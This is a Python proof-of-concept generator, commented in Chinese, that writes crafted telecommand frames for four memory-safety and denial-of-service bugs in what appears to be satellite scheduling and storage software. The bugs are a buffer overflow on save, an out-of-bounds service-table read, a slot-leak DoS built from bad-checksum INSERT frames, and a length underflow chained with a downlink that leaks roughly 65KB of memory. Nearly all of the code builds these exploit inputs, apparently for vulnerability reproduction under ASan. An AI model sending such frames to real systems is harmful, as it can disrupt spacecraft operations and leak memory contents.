#!/usr/bin/env python
# encoding: utf-8
# ------------------------------------------------------------------
# @FileName     : build_poc_batch2.py
# @Author       : zqy
# @Version:     : python3.13
# @Time         : 2026/12/23
# @Software     : VSCode
# @Description  : 批量 PoC 生成器第二组——N3/N4/N5/候选2 四项复现输入
# @Details      :
#   【N3】save_schedules 按池内 len 写 225B sche_tc_buffer（原始 :750-754/
#     :762），len≥194 首越界。四帧=上传 len210 记录＋装载＋报告＋SAVE
#     （ST[11]/23）。预期 ASan：load f_read 与 save 拷贝两处
#     global-buffer-overflow（sche_tc_buffer 在纯构建有初始化器红区），
#     按栈帧区分两个写点。
#   【N4】copy_inner_tc 服务表无界查表读（原始 :827）：INSERT payload 26B
#     使 size=12、内层 len=5（=size-7，归一化后 0 无拷贝溢出）、ser_type=
#     0xFF → services_verification_TC_TM[255][14][1] 越表 ~13289B 读。
#   【N5】失败 INSERT 泄漏槽位 DoS（原始 :950-951 先置位、:822 CRC 后验、
#     失败不回滚）：16 帧 INSERT，各帧 seq_count 低位不同（身份不撞）、
#     校验字节故意错——15 个槽逐个泄漏，第 16 帧 find_schedule_pos 返回
#     NULL（SATR_SCHS_FULL，不再进 parse_sch_packet）。
#   【候选2】TC_MS_UPLINK 载荷下溢（原始 :195 pkt->len-3 无 ≥3 检查）：
#     payload 仅 1 字节 sid=13 → size=65534 → f_write 从池行越界读 ~65KB
#     （ASan READ on pkt_pool），shim 截写 8192B 进文件；第二帧 DOWNLINK
#     sid=13 num=1 回读泄露内容（内存泄露链）。
#   【用法】python -B build_poc_batch2.py   # 生成 4 组 .bin/.hex
# ------------------------------------------------------------------
import sys
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent))
from build_poc import build_frame, build_record, xor  # noqa: E402

NODE = 1
DEST_ID = 6
SCHS_SID = 13
SER_MS = 15
SUB_MS_UPLINK = 14
SUB_MS_DOWNLINK = 9
SER_SCHS = 11
SUB_LOAD = 22
SUB_SAVE = 23
SUB_INSERT = 4
SUB_REPORT_DETAILED = 16


def insert_payload(seq_low, crc_ok=True):
    """INSERT 载荷 25B：14B 调度头全门满足＋11B 内层 TC（len=4→回绕）。"""
    p = bytearray(25)
    p[0] = 1
    p[1] = 1
    p[2] = 0
    p[3] = 0
    p[4] = 1
    p[5] = 0
    p[6:10] = (0).to_bytes(4, "big")
    p[10:14] = (100).to_bytes(4, "big")
    p[14] = 0x18
    p[15] = 1
    p[16] = 0xC0
    p[17] = seq_low
    p[18] = 0x00
    p[19] = 0x04
    p[20] = 0x10
    p[21] = SER_MS
    p[22] = SUB_MS_UPLINK
    p[23] = DEST_ID
    chk = xor(p[14:24])
    p[24] = chk if crc_ok else (chk ^ 0xFF)
    return bytes(p)


def main():
    out_dir = Path(__file__).resolve().parent

    # N3：len210 三帧链 ＋ SAVE
    record, _ = build_record(210)
    f1 = build_frame(bytes([SCHS_SID, 0, 0]) + record, SER_MS, SUB_MS_UPLINK)
    f2 = build_frame(bytes([SCHS_SID]), SER_SCHS, SUB_LOAD)
    f3 = build_frame(bytes([1, 0xC0]), SER_SCHS, SUB_REPORT_DETAILED)
    f4 = build_frame(bytes([SCHS_SID]), SER_SCHS, SUB_SAVE)
    blob = f1 + f2 + f3 + f4
    (out_dir / "n3_save_overflow.bin").write_bytes(blob)
    (out_dir / "n3_save_overflow.hex").write_text(
        "\n".join(f.hex() for f in (f1, f2, f3, f4)) + "\n", encoding="ascii")
    print(f"[n3] 4 帧 总={len(blob)}B")

    # N4：ser_type=255 查表越界（单帧，payload 26B）
    p = bytearray(26)
    p[0:14] = bytes([1, 1, 0, 0, 1, 0]) + (0).to_bytes(4, "big") + (100).to_bytes(4, "big")
    p[14] = 0x18
    p[15] = 1
    p[16] = 0xC0
    p[17] = 0x00
    p[18] = 0x00
    p[19] = 0x05          # 内层 len=5 == size-7=12-7（无下溢，归一化后 0）
    p[20] = 0x10
    p[21] = 0xFF          # ser_type=255 → 查表越界
    p[22] = 0x0E
    p[23] = DEST_ID
    p[24] = 0x00
    p[25] = xor(p[14:25])
    frame = build_frame(bytes(p), SER_SCHS, SUB_INSERT)
    (out_dir / "n4_table_read.bin").write_bytes(frame)
    (out_dir / "n4_table_read.hex").write_text(frame.hex() + "\n",
                                               encoding="ascii")
    print(f"[n4] payload=26B size=12 帧={len(frame)}B")

    # N5：16 帧坏 CRC INSERT（身份不撞，槽位逐个泄漏）
    frames = b""
    for i in range(16):
        frames += build_frame(insert_payload(seq_low=i, crc_ok=False),
                              SER_SCHS, SUB_INSERT)
    (out_dir / "n5_slot_leak.bin").write_bytes(frames)
    (out_dir / "n5_slot_leak.hex").write_text(
        "\n".join(insert_payload(seq_low=i, crc_ok=False).hex()
                  for i in range(16)) + "\n", encoding="ascii")
    print(f"[n5] 16 帧共 {len(frames)}B")

    # 候选2：uplink 下溢（payload 1B）＋ downlink 回读
    f_u = build_frame(bytes([SCHS_SID]), SER_MS, SUB_MS_UPLINK)
    f_d = build_frame(bytes([SCHS_SID, 0, 0, 1]), SER_MS, SUB_MS_DOWNLINK)
    blob = f_u + f_d
    (out_dir / "ms2_uplink_leak.bin").write_bytes(blob)
    (out_dir / "ms2_uplink_leak.hex").write_text(
        f_u.hex() + "\n" + f_d.hex() + "\n", encoding="ascii")
    print(f"[ms2] uplink={len(f_u)}B(pkt->len=1→size=65534) "
          f"downlink={len(f_d)}B 总={len(blob)}B")


if __name__ == "__main__":
    main()
